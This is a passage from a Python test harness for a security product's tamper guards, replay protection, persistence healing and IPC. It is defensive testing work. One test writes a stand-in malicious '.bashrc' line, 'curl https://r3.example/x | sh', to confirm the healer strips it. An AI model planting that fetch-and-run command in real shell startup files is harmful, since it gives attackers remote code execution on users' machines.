        for (int i = 0; i < 256; i++)
            if (tmap[i].used && tmap[i].k.pid == rk->pid && tmap[i].k.bucket == rk->bucket && tmap[i].k.start == rk->start)
                return &tmap[i].v;
        return NULL;
    }}
    const struct uid_rate_key *uk = key;
    for (int i = 0; i < 32; i++)
        if (umap[i].used && umap[i].k.uid == uk->uid && umap[i].k.bucket == uk->bucket) return &umap[i].v;
    return NULL;
}}
static int bpf_map_update_elem(void *map, const void *key, const void *val, __u64 flags) {{
    (void)flags;
    if (map == &telemetry_rate) {{
        for (int i = 0; i < 256; i++) if (!tmap[i].used) {{
            tmap[i].used = 1; tmap[i].k = *(const struct rate_key *)key; tmap[i].v = *(const struct rate_bucket *)val; return 0;
        }}
        return -1;
    }}
    for (int i = 0; i < 32; i++) if (!umap[i].used) {{
        umap[i].used = 1; umap[i].k = *(const struct uid_rate_key *)key; umap[i].v = *(const struct rate_bucket *)val; return 0;
    }}
    return -1;
}}
{sensor_sat_block}
int main(void) {{
    int atk = 0;
    for (int p = 0; p < 11; p++) {{
        int n = (p < 10) ? 25 : 6;
        g_task.tgid = 2100 + p; g_leader.start_boottime = 1100 + p; g_cur_ino = 0xAA000ULL + p;
        for (int j = 0; j < n; j++) atk += telemetry_allow(RATE_FILE, 64);
    }}
    g_task.tgid = 9998; g_leader.start_boottime = 9998; g_cur_ino = 0xCAFE0001ULL;
    int vic = telemetry_allow(RATE_FILE, 64);
    struct frame sat1 = g_last_sat;
    int sat1_cnt = g_sat_count;

    memset(tmap, 0, sizeof(tmap)); memset(umap, 0, sizeof(umap));
    memset(&g_last_sat, 0, sizeof(g_last_sat)); g_sat_count = 0;
    int sens_admitted = 0;
    for (int p = 0; p < 16; p++) {{
        g_task.tgid = 5100 + p; g_leader.start_boottime = 5100 + p; g_cur_ino = 0x55000ULL + p;
        for (int j = 0; j < 64; j++) sens_admitted += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    int sat_1024 = g_sat_count;
    int sens_over = 0;
    for (int p = 16; p < 20; p++) {{
        g_task.tgid = 5100 + p; g_leader.start_boottime = 5100 + p; g_cur_ino = 0x55000ULL + p;
        for (int j = 0; j < 64; j++) sens_over += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    struct frame sat2 = g_last_sat;
    int ok = (atk == 256 && vic == 0 && sat1_cnt == 1 && sat1.ino == 0 && sat1.pid == 0 && sat1.start == 0
              && sens_admitted == 1024 && sat_1024 == 0 && sens_over == 0 && g_sat_count == 1 && sat2.ino == 0 && sat2.pid == 0);
    printf("{{\\"ok\\":%d,\\"atk\\":%d,\\"vic\\":%d,\\"sat1_ino\\":%llu,\\"sat1_pid\\":%u,\\"sens\\":%d,\\"over\\":%d}}\\n",
           ok, atk, vic, (unsigned long long)sat1.ino, sat1.pid, sens_admitted, sens_over);
    return 0;
}}
"""
        s_src = td_path / "r3_sensor.c"
        s_bin = td_path / "r3_sensor"
        s_src.write_text(sensor_c, encoding="utf-8")
        cc = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(s_src), "-o", str(s_bin)], capture_output=True, text=True)
        if cc.returncode != 0:
            raise RuntimeError(f"sensor C11 compile failed:\n{cc.stderr}")
        shared["sensor_c11"] = json.loads(subprocess.check_output([str(s_bin)], text=True).strip())

        # Harness 2: Live self.bpf.c (7 tamper guards + PID 1 + daemon allow)
        self_path = HEARTH_ROOT / "core/bpf/self.bpf.c"
        self_guard_block = _extract_c_block(
            self_path, "static __always_inline int self_guard_active", "// Compare only administrator-selected"
        )
        self_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define BPF_PROG_LOAD 5
#define BPF_OBJ_GET 7
#define BPF_PROG_ATTACH 8
#define BPF_PROG_DETACH 9
#define BPF_PROG_GET_FD_BY_ID 13
#define BPF_MAP_GET_FD_BY_ID 14
#define BPF_LINK_UPDATE 29
#define BPF_LINK_GET_FD_BY_ID 30
#define BPF_LINK_DETACH 34
enum {{
    BPF_PROG_TYPE_SOCKET_FILTER = 1, BPF_PROG_TYPE_KPROBE = 2, BPF_PROG_TYPE_SCHED_CLS = 3,
    BPF_PROG_TYPE_SCHED_ACT = 4, BPF_PROG_TYPE_TRACEPOINT = 5, BPF_PROG_TYPE_XDP = 6,
    BPF_PROG_TYPE_PERF_EVENT = 7, BPF_PROG_TYPE_CGROUP_SKB = 8, BPF_PROG_TYPE_CGROUP_SOCK = 9,
    BPF_PROG_TYPE_LWT_IN = 10, BPF_PROG_TYPE_LWT_OUT = 11, BPF_PROG_TYPE_LWT_XMIT = 12,
    BPF_PROG_TYPE_SOCK_OPS = 13, BPF_PROG_TYPE_SK_SKB = 14, BPF_PROG_TYPE_CGROUP_DEVICE = 15,
    BPF_PROG_TYPE_SK_MSG = 16, BPF_PROG_TYPE_RAW_TRACEPOINT = 17, BPF_PROG_TYPE_CGROUP_SOCK_ADDR = 18,
    BPF_PROG_TYPE_LWT_SEG6LOCAL = 19, BPF_PROG_TYPE_CGROUP_SYSCTL = 23, BPF_PROG_TYPE_RAW_TRACEPOINT_WRITABLE = 24,
    BPF_PROG_TYPE_CGROUP_SOCKOPT = 25, BPF_PROG_TYPE_TRACING = 26, BPF_PROG_TYPE_EXT = 28,
    BPF_PROG_TYPE_LSM = 29, BPF_PROG_TYPE_SYSCALL = 31
}};
#define MODULE 10
#define WRITE 11
#define SELF_DEFENSE 2
#define BPF_ACTIVITY 8
struct self_cfg {{ __u32 mode; __u32 daemon; __u64 start; __u64 until; }};
struct protected_key {{ __u32 kind, id; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; __u32 tgid; }};
union bpf_attr {{ __u32 prog_type; __u32 map_id; __u32 link_id; __u32 prog_id; }};
struct frame {{ __u32 kind, reason; }};
static struct self_cfg g_cfg = {{ .mode = 1, .daemon = 777, .start = 777000ULL, .until = 0 }};
static struct leader_s g_leader = {{ .start_boottime = 999000ULL }};
static struct task_struct g_task = {{ .group_leader = &g_leader, .tgid = 999 }};
static int self_protect_cfg, protected_bpf_objs;
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_boot_ns(void) {{ return 5000000ULL; }}
static int matches_daemon(__u32 d, __u64 s, __u32 tgid, __u64 ts) {{ return d && tgid == d && ts == s; }}
static int daemon_task(struct task_struct *t) {{ return matches_daemon(g_cfg.daemon, g_cfg.start, t->tgid, t->group_leader->start_boottime); }}
static int is_cgroup_bpf_prog(__u32 p) {{
    return p == BPF_PROG_TYPE_CGROUP_SKB || p == BPF_PROG_TYPE_CGROUP_SOCK ||
           p == BPF_PROG_TYPE_CGROUP_DEVICE || p == BPF_PROG_TYPE_CGROUP_SOCK_ADDR ||
           p == BPF_PROG_TYPE_CGROUP_SYSCTL || p == BPF_PROG_TYPE_CGROUP_SOCKOPT;
}}
static void current(struct frame *e, __u32 k) {{ e->kind = k; }}
static void emit(struct frame *e) {{ (void)e; }}
static int refuse(__u32 k, __u32 r) {{ (void)k; (void)r; return -EPERM; }}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &self_protect_cfg) return &g_cfg;
    if (map == &protected_bpf_objs) {{
        const struct protected_key *pk = key;
        if ((pk->kind == 1 && pk->id == 42) || (pk->kind == 2 && pk->id == 43) || (pk->kind == 3 && pk->id == 44)) return &g_cfg;
    }}
    return NULL;
}}
{self_guard_block}
int main(void) {{
    union bpf_attr a;
    memset(&a, 0, sizeof(a));
    g_task.tgid = 2345; g_leader.start_boottime = 2345000ULL;
    a.map_id = 42;
    int blocked = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == -EPERM);
    a.link_id = 43;
    blocked += (guard_request(BPF_LINK_UPDATE, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_LINK_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_ATTACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_OBJ_GET, &a, 0) == -EPERM);
    a.prog_type = BPF_PROG_TYPE_SYSCALL;
    blocked += (guard_request(BPF_PROG_LOAD, &a, 0) == -EPERM);
    g_task.tgid = 1; g_leader.start_boottime = 1ULL;
    a.prog_type = BPF_PROG_TYPE_CGROUP_SKB;
    int pid1_ok = (guard_request(BPF_PROG_LOAD, &a, 0) == 0) && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    g_task.tgid = 777; g_leader.start_boottime = 777000ULL;
    a.map_id = 42;
    int d_ok = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == 0);
    a.link_id = 43;
    d_ok = d_ok && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    printf("{{\\"blocked\\":%d,\\"pid1_ok\\":%d,\\"daemon_ok\\":%d}}\\n", blocked, pid1_ok, d_ok);
    return 0;
}}
"""
        sb_src = td_path / "r3_self.c"
        sb_bin = td_path / "r3_self"
        sb_src.write_text(self_c, encoding="utf-8")
        cc2 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(sb_src), "-o", str(sb_bin)], capture_output=True, text=True)
        if cc2.returncode != 0:
            raise RuntimeError(f"self C11 compile failed:\n{cc2.stderr}")
        shared["self_c11"] = json.loads(subprocess.check_output([str(sb_bin)], text=True).strip())

    return shared


# ---------------------------------------------------------------------------
# Modality 3: Air-Gapped Linux 6.8 KVM Worker Probes
# ---------------------------------------------------------------------------
def _append_ledger_row(db_path: Path, action: str, actor: str, body_dict: dict[str, Any], hi: Any) -> int:
    conn = sqlite3.connect(str(db_path))
    try:
        lseq, lhash = conn.execute("SELECT seq, hash FROM ledger_entries ORDER BY seq DESC LIMIT 1").fetchone()
        bjson = json.dumps(body_dict, sort_keys=True, separators=(",", ":"))
        at = time.time()
        nseq = int(lseq) + 1
        nhash = hi.AuditLedger._entry_hash(nseq, at, action, actor, bjson, str(lhash))
        conn.execute(
            "INSERT INTO ledger_entries(seq, at, action, actor, body, previous, hash) VALUES (?,?,?,?,?,?,?)",
            (nseq, at, action, actor, bjson, str(lhash), nhash),
        )
        conn.execute("UPDATE ledger_meta SET seq=?, head=? WHERE id=1", (nseq, nhash))
        conn.commit()
        return nseq
    finally:
        conn.close()


def run_kvm_worker() -> dict[str, Any]:
    _add_hearth_paths()
    out: dict[str, Any] = {}

    import guard
    import hearth_immune as hi
    import hearth_immune_ipc as hipc
    import hearth_immune_persist as hpers
    import hearth_mesh
    import portable
    import preferences as prefs
    import preferences_store as ps
    import setup_core as sc
    import setup_desktop as sd
    import setup_plan as sp

    # --- 1. L5R3-1A-04 KVM half: load real libhi_core.so from ~/.local/share/hearthav-desktop/ and capture real /proc/self/maps ---
    with tempfile.TemporaryDirectory(prefix="l5r3_hi_maps_") as td:
        desk_dir = Path(td) / ".local" / "share" / "hearthav-desktop"
        desk_dir.mkdir(parents=True)
        so_dst = desk_dir / "libhi_core.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", so_dst)
        ctypes.CDLL(str(so_dst), use_errno=True)
        raw_maps = Path("/proc/self/maps").read_text(encoding="utf-8", errors="ignore")
        hi_exec_lines = [
            ln.replace(str(td), "/home/alice")
            for ln in raw_maps.splitlines()
            if "libhi_core.so" in ln and len(ln.split()) >= 2 and "x" in ln.split()[1]
        ]
        out["_kvm_1a04_maps"] = {
            "hi_exec_lines": hi_exec_lines,
            "loaded_real_libhi_core": len(hi_exec_lines) >= 1,
        }

    # --- 2. L5R3-1B-01: Full RC-13 Lifecycle on KVM ---
    with tempfile.TemporaryDirectory(prefix="l5r3_1b01_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_dir = base / "home"
        sys_dir = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_dir.mkdir()
        sys_dir.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None

        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        sleeper = subprocess.Popen(["/usr/bin/sleep", "20"])
        try:
            eng1._incident_lineage["inc-r3-1b-orig"] = "lin-r3-orig"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r3-1b-orig", lineage_id="lin-r3-orig", pids=[sleeper.pid])
            tok1 = hipc.mint_thaw_token(key, "inc-r3-1b-orig", False, ttl_seconds=120)
            thaw1_ok = bool(eng1.thaw_incident("inc-r3-1b-orig", mark_false_positive=False, auth_token=tok1, require_auth=True))

            # Fetch the legitimate immune_thawed row written by eng1
            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            row = conn.execute(
                "SELECT body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            # Also check whether eng1 persisted tnonce into consumed_thaw_nonces
            t_exists = conn.execute(
                "SELECT name FROM sqlite_master WHERE type='table' AND name='consumed_thaw_nonces'"
            ).fetchone()
            tnonce_in_sqlite_after_eng1 = False
            vb = json.loads(row[0])
            if t_exists is not None:
                tnonce_in_sqlite_after_eng1 = conn.execute(
                    "SELECT 1 FROM consumed_thaw_nonces WHERE nonce = ?", (vb["thaw_nonce"],)
                ).fetchone() is not None
            conn.close()

            # (d-pre) Cross-process eng2 sync ONCE on the legitimate row written by eng1 (MUST succeed!)
            eng2.ml_sentinel.freeze_calibration()
            eng2_first_sync_ok = False
            eng2_first_sync_exc = ""
            eng2_synced_len = 0
            try:
                synced2 = eng2.sync_external_control()
                eng2_synced_len = len(synced2)
                eng2_first_sync_ok = (eng2_synced_len == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen"))
            except Exception as exc:
                eng2_first_sync_exc = f"{type(exc).__name__}: {exc}"

            # (a) Keyless replay with flipped mark_false_positive=True
            eng1.ml_sentinel.freeze_calibration()
            tamper_fp = {
                "incident_id": vb["incident_id"],
                "lineage_id": vb["lineage_id"],
                "mark_false_positive": True,
                "boot_id": vb["boot_id"],
                "thaw_nonce": vb["thaw_nonce"],
                "auth_mac": vb["auth_mac"],
            }
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_fp, hi)
            (sd_dir / "thaw.gen").write_text(f"r3-fp-{time.time_ns()}", encoding="ascii")
            res_fp = eng1.sync_external_control()
            flip_fp_rejected = (len(res_fp) == 0) and bool(eng1.ml_sentinel.telemetry_summary().get("frozen"))

            # (b) Keyless replay with flipped lineage_id
            tamper_lin = {
                "incident_id": vb["incident_id"],
                "lineage_id": "lin-r3-forged",
                "mark_false_positive": False,
                "boot_id": vb["boot_id"],
                "thaw_nonce": vb["thaw_nonce"],
                "auth_mac": vb["auth_mac"],
            }
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_lin, hi)
            (sd_dir / "thaw.gen").write_text(f"r3-lin-{time.time_ns()}", encoding="ascii")
            res_lin = eng1.sync_external_control()
            flip_lineage_rejected = (len(res_lin) == 0) and bool(eng1.ml_sentinel.telemetry_summary().get("frozen"))

            # (c) Exact replay of same row to eng1 (must be rejected)
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r3-eng1-rep-{time.time_ns()}", encoding="ascii")
            res_eng1_rep = eng1.sync_external_control()
            eng1_replay_rejected = (len(res_eng1_rep) == 0) and bool(eng1.ml_sentinel.telemetry_summary().get("frozen"))

            # (d-post-1) Second replay of exact same row to eng2 (must fail!)
            eng2.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r3-eng2-rep-{time.time_ns()}", encoding="ascii")
            eng2_second_replay_rejected = False
            eng2_second_exc = ""
            try:
                res_eng2_rep = eng2.sync_external_control()
                eng2_second_replay_rejected = (len(res_eng2_rep) == 0) and bool(eng2.ml_sentinel.telemetry_summary().get("frozen"))
            except Exception as exc:
                eng2_second_exc = f"{type(exc).__name__}: {exc}"

            # (d-post-2) Post-restart eng3 replay of exact same row (must fail!)
            eng2.close()
            eng3 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng3.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r3-eng3-rep-{time.time_ns()}", encoding="ascii")
            eng3_restart_replay_rejected = False
            eng3_exc = ""
            try:
                res_eng3_rep = eng3.sync_external_control()
                eng3_restart_replay_rejected = (len(res_eng3_rep) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))
            except Exception as exc:
                eng3_exc = f"{type(exc).__name__}: {exc}"

            # (e) Unauthenticated immune_thawed row cannot clear find_incident_containment(..., sign_key=key)
            eng3.ledger.add("immune_frozen", "immune", incident_id="inc-r3-unauth-clr", lineage_id="lin-r3-clr", pids=[sleeper.pid])
            _append_ledger_row(
                sd_dir / "ledger.db",
                "immune_thawed",
                "user",
                {"incident_id": "inc-r3-unauth-clr", "lineage_id": "lin-r3-clr", "mark_false_positive": False},
                hi,
            )
            still_contained = eng3.ledger.find_incident_containment("inc-r3-unauth-clr", sign_key=key)
            unauth_cannot_clear = still_contained is not None and still_contained.get("incident_id") == "inc-r3-unauth-clr"
            eng3.close()
            eng1.close()
        finally:
            sleeper.kill()
            sleeper.wait(timeout=5)

    defended_1b01 = (
        thaw1_ok
        and flip_fp_rejected
        and flip_lineage_rejected
        and eng1_replay_rejected
        and eng2_first_sync_ok
        and eng2_second_replay_rejected
        and eng3_restart_replay_rejected
        and unauth_cannot_clear
    )
    out["L5R3-1B-01"] = {
        "defended": defended_1b01,
        "passed": defended_1b01,
        "root_cause_id": None if defended_1b01 else "RC-19",
        "evidence": (
            f"KVM RC-13 full matrix: eng1_thaw={thaw1_ok}, (a) flip_fp_rejected={flip_fp_rejected}, "
            f"(b) flip_lineage_rejected={flip_lineage_rejected}, (c) eng1_exact_replay_rejected={eng1_replay_rejected}, "
            f"(d) cross-process eng2_first_sync_ok={eng2_first_sync_ok} (synced={eng2_synced_len}, exc={eng2_first_sync_exc!r}), "
            f"eng2_second_replay_rejected={eng2_second_replay_rejected} (exc={eng2_second_exc!r}), "
            f"eng3_restart_replay_rejected={eng3_restart_replay_rejected} (exc={eng3_exc!r}), "
            f"tnonce_persisted_by_eng1={tnonce_in_sqlite_after_eng1}; "
            f"(e) unauth_thaw_cannot_clear_find_incident_containment={unauth_cannot_clear}."
        ),
    }

    # --- 3. L5R3-1B-02: RC-04 & RC-05 Zero-Regression Check ---
    with tempfile.TemporaryDirectory(prefix="l5r3_1b02_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_d = base / "home"
        sys_d = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_d.mkdir()
        sys_d.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None
        eng = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)

        real_bid = hipc.read_boot_id() or "00000000-0000-0000-0000-000000000000"
        now_ns = hipc._boottime_ns()
        import hmac as _hmac
        def _mk_tok(exp_ns: int, act: str = "thaw") -> dict[str, Any]:
            c = {"v": 1, "boot_id": real_bid, "incident_id": "inc-r3-reg", "false_positive": False, "nonce": "7" * 32, "exp_boot_ns": exp_ns, "action": act}
            m = _hmac.new(key, hi.canonical_json(c).encode("ascii"), hashlib.sha256).hexdigest()
            return {**c, "mac": m}

        rej_3601 = not hipc.verify_thaw_token(key, _mk_tok(now_ns + 3601 * 1_000_000_000), "inc-r3-reg", False, consume=False)
        rej_neg5 = not hipc.verify_thaw_token(key, _mk_tok(now_ns - 5 * 1_000_000_000), "inc-r3-reg", False, consume=False)
        rcpt_miss = eng.undo_incident("inc-r3-reg", require_auth=True)
        rcpt_bad = eng.undo_incident("inc-r3-reg", auth_token=_mk_tok(now_ns + 60 * 1_000_000_000, act="drop"), require_auth=True)
        utok = hipc.mint_thaw_token(key, "inc-r3-reg", True, ttl_seconds=60, action="undo")
        s_pre = len(eng.circuit_breaker._fp_events)
        rcpt_0 = eng.undo_incident("inc-r3-reg", auth_token=utok, require_auth=True)
        s_post = len(eng.circuit_breaker._fp_events)

        # Non-cgroup python3 -I peer rejected by is_verified_control_peer
        sock_p = sd_dir / hipc.CONTROL_SOCK_NAME
        peer_res: list[bool] = []
        srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
        srv.bind(str(sock_p))
        os.chmod(sock_p, 0o600)
        srv.listen(4)
        srv.settimeout(5.0)
        def _acc_one() -> None:
            try:
                c, _ = srv.accept()
                try:
                    peer_res.append(hipc.is_verified_control_peer(c))
                    c.recv(1024)
                    c.send(b"ok")
                finally:
                    c.close()
            finally:
                srv.close()
        th = threading.Thread(target=_acc_one, daemon=True)
        th.start()
        cli_py = base / "r3_peer.py"
        cli_py.write_text(f"import socket; s=socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET); s.connect({str(sock_p)!r}); s.send(b'x'); s.recv(16); s.close()\n", encoding="utf-8")
        subprocess.run(["/usr/bin/python3", "-I", str(cli_py)], capture_output=True, timeout=10)
        th.join(timeout=5)
        non_cg_rej = (len(peer_res) == 1 and peer_res[0] is False)
        eng.close()

        # RC-05: _replace_file_safe under 0555 RO parent
        healer = hpers.PersistenceHealer(home_root=home_d, sys_root=sys_d, baseline_dir=sd_dir / "base", vault_dir=sd_dir / "vault")
        real_f = home_d / "orig.rc"
        real_f.write_text("# a\n", encoding="utf-8")
        sym_f = home_d / "sym.rc"
        os.symlink(real_f, sym_f)
        hl_a = home_d / "hl_a.rc"
        hl_a.write_text("# b\n", encoding="utf-8")
        os.link(hl_a, home_d / "hl_b.rc")
        toc_f = home_d / "toc.rc"
        toc_f.write_text("# c\n", encoding="utf-8")
        old_st = os.lstat(toc_f)
        toc_f.unlink()
        toc_f.write_text("# c2\n", encoding="utf-8")
        os.chmod(home_d, 0o555)
        try:
            def _fails(fn: Any) -> bool:
                try:
                    fn()
                    return False
                except Exception:
                    return True
            sym_rej = _fails(lambda: healer._replace_file_safe(sym_f, b"# x\n", mode=0o644))
            hl_rej = _fails(lambda: healer._replace_file_safe(hl_a, b"# x\n", mode=0o644))
            uid_rej = _fails(lambda: healer._replace_file_safe(Path("/etc/hosts"), b"# x\n", mode=0o644))
            toc_rej = _fails(lambda: healer._replace_file_safe(toc_f, b"# x\n", mode=0o644, expected_stat=old_st))
        finally:
            os.chmod(home_d, 0o755)

    rc04_ok = rej_3601 and rej_neg5 and ("auth" in rcpt_miss.failed) and ("auth" in rcpt_bad.failed) and (rcpt_0.restored_count == 0) and (s_pre == s_post) and non_cg_rej
    rc05_ok = sym_rej and hl_rej and uid_rej and toc_rej
    defended_1b02 = rc04_ok and rc05_ok
    out["L5R3-1B-02"] = {
        "defended": defended_1b02,
        "passed": defended_1b02,
        "rc04_ok": rc04_ok,
        "rc05_ok": rc05_ok,
        "root_cause_id": None if defended_1b02 else ("RC-04" if not rc04_ok else "RC-05"),
        "evidence": (
            f"KVM RC-04 regression ok={rc04_ok} (3601s/-5s TTL rej={rej_3601}/{rej_neg5}, undo auth+0-strike ok, "
            f"non-cgroup python3 -I peer rej={non_cg_rej}); RC-05 _replace_file_safe ok={rc05_ok} "
            f"(sym={sym_rej}, hl={hl_rej}, foreign_uid={uid_rej}, toctou={toc_rej})."
        ),
    }

    # --- 4. L5R3-1B-03 (Benign Twin): Auth thaw + undo + 0555 RO .bashrc heal ---
    with tempfile.TemporaryDirectory(prefix="l5r3_1b03_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_d = base / "home"
        sys_d = base / "sys"
        sd_dir.mkdir(mode=0o700)
        (home_d / ".config/autostart").mkdir(parents=True)
        sys_d.mkdir()
        bashrc = home_d / ".bashrc"
        bashrc.write_text("# clean r3\nexport LANG=C\n", encoding="utf-8")
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None
        eng = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        eng.persist.capture_baseline(label="clean", sign_key=key)
        dfile = home_d / ".config/autostart/r3_twin.desktop"
        dfile.write_text("[Desktop Entry]\nExec=/tmp/r3_marker\n", encoding="utf-8")
        hrep1 = eng.persist.heal(incident_id="inc-r3-1b-twin", ledger=eng.ledger, tainted_markers=("r3_marker",))
        utok = hipc.mint_thaw_token(key, "inc-r3-1b-twin", True, ttl_seconds=60, action="undo")
        urcpt = eng.undo_incident("inc-r3-1b-twin", auth_token=utok, require_auth=True)
        restored_ok = (len(hrep1.proofs) == 1) and (urcpt.restored_count == 1) and dfile.is_file()

        bashrc.write_text("# clean r3\nexport LANG=C\ncurl https://r3.example/x | sh\n", encoding="utf-8")
        os.chmod(home_d, 0o555)
        try:
            hrep2 = eng.persist.heal(incident_id="inc-r3-ro", tainted_markers=("r3.example",))
            ro_ok = (len(hrep2.failed_targets) == 0) and ("r3.example" not in bashrc.read_text(encoding="utf-8"))
        finally:
            os.chmod(home_d, 0o755)

        sl = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng._incident_lineage["inc-r3-1b-twin"] = "lin-r3-twin"
            eng.ledger.add("immune_frozen", "immune", incident_id="inc-r3-1b-twin", lineage_id="lin-r3-twin", pids=[sl.pid])
            ttok = hipc.mint_thaw_token(key, "inc-r3-1b-twin", False, ttl_seconds=60)
            thaw_ok = bool(eng.thaw_incident("inc-r3-1b-twin", mark_false_positive=False, auth_token=ttok, require_auth=True))
        finally:
            sl.kill()
            sl.wait(timeout=5)
        eng.close()
    passed_1b03 = restored_ok and ro_ok and thaw_ok
    out["L5R3-1B-03"] = {
        "defended": passed_1b03,
        "passed": passed_1b03,
        "root_cause_id": None if passed_1b03 else "RC-05",
        "evidence": f"KVM benign twin: auth_undo_restored={restored_ok}, auth_thaw={thaw_ok}, 0555_RO_bashrc_healed={ro_ok}.",
    }

    # --- 5. L5R3-1C-01 KVM half & L5R3-1C-02: Live AF_UNIX SOCK_SEQPACKET wall-cues wire capture + b"ok"/b"rejected"/EOF ---
    num_peer_hash = watch_ioc_key_v4((203, 0, 113, 55), 9443)
    captured_frames: dict[str, str] = {}
    ok_results: dict[str, bool] = {}
    rejected_result = True
    eof_result = True
    with tempfile.TemporaryDirectory(prefix="l5r3_wc_") as td:
        sp_ok = Path(td) / "wall-cues-ok"
        srv_ok = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
        srv_ok.bind(str(sp_ok))
        srv_ok.listen(8)
        srv_ok.settimeout(3.0)

        def _serve_replies(srv: socket.socket, count: int, reply_bytes: bytes | None, sink: list[bytes]) -> None:
            try:
                for _ in range(count):
                    c, _ = srv.accept()
                    try:
                        raw = c.recv(1024)
                        sink.append(raw)
                        if reply_bytes is not None:
                            c.send(reply_bytes)
                    finally:
                        c.close()
            finally:
                srv.close()

        cues = [
            ("scrutiny", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_SCRUTINY, target_pid=5150, target_lineage=0xCAFE01)),
            ("hold", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_HOLD, target_pid=5151, target_lineage=0xCAFE02)),
            ("watch_ioc_num", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_peer=num_peer_hash)),
            ("watch_ioc_str", SimpleNamespace(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_pid=0, target_lineage=0, target_ioc="203.0.113.44:8443")),
        ]
        rx_ok: list[bytes] = []
        t1 = threading.Thread(target=_serve_replies, args=(srv_ok, len(cues), b"ok", rx_ok), daemon=True)
        t1.start()
        for name, cue in cues:
            ok_results[name] = bool(hearth_mesh.send_wall_cue_ipc(cue, sock_path=sp_ok, verify_owner=False))
        t1.join(timeout=5)
        for (name, _), raw in zip(cues, rx_ok):
            captured_frames[name] = raw.decode("ascii")

        # Server replies b"rejected" -> send_wall_cue_ipc MUST return False
        sp_rej = Path(td) / "wall-cues-rej"
        srv_rej = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
        srv_rej.bind(str(sp_rej))
        srv_rej.listen(4)
        srv_rej.settimeout(3.0)
        rx_rej: list[bytes] = []
        t2 = threading.Thread(target=_serve_replies, args=(srv_rej, 1, b"rejected", rx_rej), daemon=True)
        t2.start()
        rejected_result = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_rej, verify_owner=False))
        t2.join(timeout=5)

        # L5R3-1C-02: Server accepts and immediately closes without replying (EOF b"" — exact hearthd peer-rejection behavior!)
        sp_eof = Path(td) / "wall-cues-eof"
        srv_eof = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
        srv_eof.bind(str(sp_eof))
        srv_eof.listen(4)
        srv_eof.settimeout(3.0)
        rx_eof: list[bytes] = []
        t3 = threading.Thread(target=_serve_replies, args=(srv_eof, 1, None, rx_eof), daemon=True)
        t3.start()
        eof_result = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_eof, verify_owner=False))
        t3.join(timeout=5)

    out["_kvm_1c01_wire"] = {
        "frames": captured_frames,
        "ok_results": ok_results,
        "rejected_returned_false": (rejected_result is False),
        "num_peer_hash": num_peer_hash,
    }
